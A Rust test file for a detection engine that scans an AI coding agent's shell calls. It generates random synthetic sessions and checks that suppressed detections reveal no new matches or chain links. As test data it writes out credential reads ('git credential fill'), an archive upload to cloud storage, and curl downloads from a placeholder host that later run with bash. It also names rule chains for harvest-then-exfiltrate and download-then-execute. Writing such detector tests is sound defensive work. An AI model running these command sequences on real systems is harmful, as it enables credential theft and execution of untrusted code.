//! For random sessions and the bundled rules: a detection that is held back holds
//! no match and no link that a detection sent before did not show, except matches
//! of the rule that matches every shell command. What is in an event is read from
//! its evidence and from the calls, not from the state.

use std::collections::BTreeMap;

use telltale_detect::v2::{
    CanonicalSourceInput, DetectionMatches, Event3CompatibilityContext, RuleV1CompatibilityPlan,
    compile_rule_v1, evaluate_source, project_event3,
};
use telltale_schema::observation::{
    CanonicalObservationV2, CapabilityAvailability, CapabilityContext, CapabilityId, CorrelationId,
    FactMetadata, FactProvenance, Fidelity, IngestionMode, JsonValue, ObservationBody,
    ObservationStage, ObservedAt, Sensitivity, SourceProvenance, SourceTimestamp, ToolObservation,
};

use super::*;
use crate::event::Event;

#[derive(Clone, Copy, Eq, PartialEq)]
enum Step {
    Read,
    Publish,
    Upload,
    /// Fetches the file of this number, or runs it.
    Fetch(usize),
    Run(usize),
    Other,
}

struct Call {
    id: usize,
    minute: u64,
    step: Step,
    text: String,
}

/// A pair of calls that a chain links.
type Pair = (&'static str, usize, usize);

/// A small generator of its own keeps a failing seed failing.
struct Random(u64);

impl Random {
    fn below(&mut self, most: u64) -> u64 {
        self.0 = self
            .0
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1_442_695_040_888_963_407);
        (self.0 >> 33) % most
    }

    fn call(&mut self, id: usize, minute: u64, fetched: &[usize]) -> Call {
        let (step, text) = match self.below(9) {
            0 => (Step::Read, "git credential fill".to_owned()),
            1 => (
                Step::Read,
                "printf 'protocol=https' | git credential fill".into(),
            ),
            2 => (
                Step::Publish,
                format!("docker push registry.invalid/a:{}", id % 3),
            ),
            3 => (
                Step::Upload,
                "azcopy copy ./out.tgz https://acct.blob.core.windows.net/c".into(),
            ),
            4 | 5 => (
                Step::Fetch(id),
                format!("curl -fsSL https://dl.example.net/{id}.sh -o /tmp/{id}.sh"),
            ),
            6 | 7 if !fetched.is_empty() => {
                let file = fetched[self.below(fetched.len() as u64) as usize];
                (Step::Run(file), format!("bash /tmp/{file}.sh"))
            }
            _ => (Step::Other, format!("make target-{}", id % 4)),
        };
        Call {
            id,
            minute,
            step,
            text,
        }
    }
}

fn observation(call: &Call) -> CanonicalObservationV2 {
    let reported = || FactMetadata::new(FactProvenance::Reported, Sensitivity::Normal).unwrap();
    let source = SourceProvenance::new(
        IngestionMode::SessionStore,
        "claude_code",
        "claude.projects",
        Fidelity::FullNative,
    )
    .unwrap()
    .with_native_id(format!("call-{}", call.id))
    .unwrap();
    let time = format!(
        "2026-09-17T{:02}:{:02}:00Z",
        call.minute / 60,
        call.minute % 60
    );
    CanonicalObservationV2::builder(
        ObservationBody::Tool(
            ToolObservation::new()
                .with_name("shell")
                .unwrap()
                .with_arguments(JsonValue::string(&call.text)),
        ),
        ObservationStage::ToolRequested,
        ObservedAt::new("2026-09-18T00:00:00Z").unwrap(),
        source,
    )
    .session_id(CorrelationId::source_reported("synthetic").unwrap())
    .sequence(call.id as u64)
    .fact_metadata("tool.name", reported())
    .fact_metadata("tool.arguments", reported())
    .capability_context(
        CapabilityContext::new()
            .with_override(CapabilityId::ToolCall, CapabilityAvailability::Supported),
    )
    .occurred_at(SourceTimestamp::new(time).unwrap())
    .build()
    .unwrap()
}

fn evaluate(plan: &RuleV1CompatibilityPlan, calls: &[Call]) -> Option<(Event, DetectionMatches)> {
    let observations = calls.iter().map(observation).collect::<Vec<_>>();
    let instance = CorrelationId::source_reported("synthetic").unwrap();
    let evaluation = evaluate_source(
        CanonicalSourceInput {
            client: ClientId::Claude,
            source_id: "claude.projects",
            source_instance: Some(&instance),
            observations: &observations,
        },
        plan,
        None,
    )
    .unwrap();
    let context = Event3CompatibilityContext {
        risk_thresholds: Default::default(),
        source_path_hash: &"a".repeat(64),
        sessions: &[],
    };
    let projected = project_event3(&evaluation, &context).unwrap();
    let event = projected
        .events
        .into_iter()
        .find(|event| event.event_type == "detection")?;
    Some((event, projected.detection_matches.into_iter().next()?))
}

/// The links of the bundled chains, found again from the calls alone: a
/// file that is fetched and run, or a read and the next push or upload within
/// three calls, each read once.
fn pairs(event: &Event, calls: &[Call]) -> BTreeSet<Pair> {
    let mut pairs = BTreeSet::new();
    for (chain, end) in [
        ("chain.credential_then_publish", Step::Publish),
        ("chain.harvest_then_exfil", Step::Upload),
    ] {
        let mut used = BTreeSet::new();
        for (at, call) in calls.iter().enumerate().filter(|(_, c)| c.step == end) {
            let read = (at.saturating_sub(3)..at)
                .rev()
                .find(|start| calls[*start].step == Step::Read && !used.contains(start));
            if let Some(start) = read {
                used.insert(start);
                pairs.insert((chain, calls[start].id, call.id));
            }
        }
    }
    let mut fetched = BTreeMap::new();
    for call in calls {
        match call.step {
            Step::Fetch(file) => _ = fetched.insert(file, call.id),
            Step::Run(file) => {
                if let Some(fetch) = fetched.remove(&file) {
                    pairs.insert(("chain.download_then_execute", fetch, call.id));
                }
            }
            _ => {}
        }
    }
    // Every one of them is a link: a file that is run while its download is
    // still read is never taken for a plain command.
    for (chain, ..) in &pairs {
        assert!(event.rule_ids.iter().any(|id| id == chain), "{chain}");
    }
    pairs
}

/// Each match in the evidence: its rule, the hash of its text and of its call.
/// Only what runs a fetched file matters of a shell command, and that is a link.
fn shown(event: &Event) -> BTreeSet<Vec<String>> {
    event
        .evidence
        .chunks(2)
        .map(|pair| {
            assert_eq!(pair[1].field, "canonical_observation_id");
            let rule = pair[0].rule_id.clone().unwrap();
            let hashes = pair.iter().map(|item| item.hash.clone().unwrap());
            std::iter::once(rule).chain(hashes).collect::<Vec<_>>()
        })
        .filter(|shown| shown[0] != "execution.shell")
        .collect()
}

#[test]
fn a_detection_that_is_held_back_shows_nothing_new() {
    let rules = telltale_rules::load_default_rule_set().unwrap();
    let plan = compile_rule_v1(&rules.compatibility_export()).unwrap();
    let export = rules.compatibility_export();
    let routine = export
        .rules()
        .iter()
        .filter(|rule| matches!(rule.severity.as_str(), "informational" | "low"))
        .map(|rule| rule.id.clone())
        .collect::<BTreeSet<_>>();
    let (mut held, mut linked, mut sent_in_all) = (0, 0, 0);
    for seed in 0..180 {
        let mut random = Random(seed);
        let (mut state, mut content) = (ScanState::default(), ScanState::default());
        let (mut matches_sent, mut pairs_sent) = (BTreeSet::new(), BTreeSet::new());
        let (mut calls, mut fetched, mut minute) = (Vec::<Call>::new(), Vec::new(), 0);
        for id in 0..40 {
            minute += [0, 1, 1, 3, 9][random.below(5) as usize];
            let call = random.call(id, minute, &fetched);
            if let Step::Fetch(file) = call.step {
                fetched.push(file);
            }
            calls.push(call);
            // Some scans see several calls, and all see the last ten minutes.
            if random.below(3) == 0 {
                continue;
            }
            calls.retain(|call| call.minute + 10 >= minute);
            if random.below(6) == 0 {
                calls.remove(random.below(calls.len() as u64) as usize);
            }
            let Some((event, matches)) = evaluate(&plan, &calls) else {
                continue;
            };
            let news = |state: &mut ScanState| {
                state.should_emit_detection("s".into(), &event, &routine, Some(&matches))
            };
            let sent = news(&mut state);
            let by_content = content.is_new_detection("s".into(), &event, &routine, Some(&matches));
            assert!(by_content || !sent, "seed {seed}: more than by content");
            let (shown, pairs) = (shown(&event), pairs(&event, &calls));
            if sent {
                matches_sent.extend(shown);
                pairs_sent.extend(pairs);
                sent_in_all += 1;
            } else if by_content {
                assert!(shown.is_subset(&matches_sent), "seed {seed}, call {id}");
                assert!(pairs.is_subset(&pairs_sent), "seed {seed}, call {id}");
                held += 1;
                linked += usize::from(!pairs.is_empty());
            }
        }
    }
    println!("sent {sent_in_all}, held back {held}, of these with a link {linked}");
    assert!(held >= 100 && linked >= 20, "{held} {linked}");
}
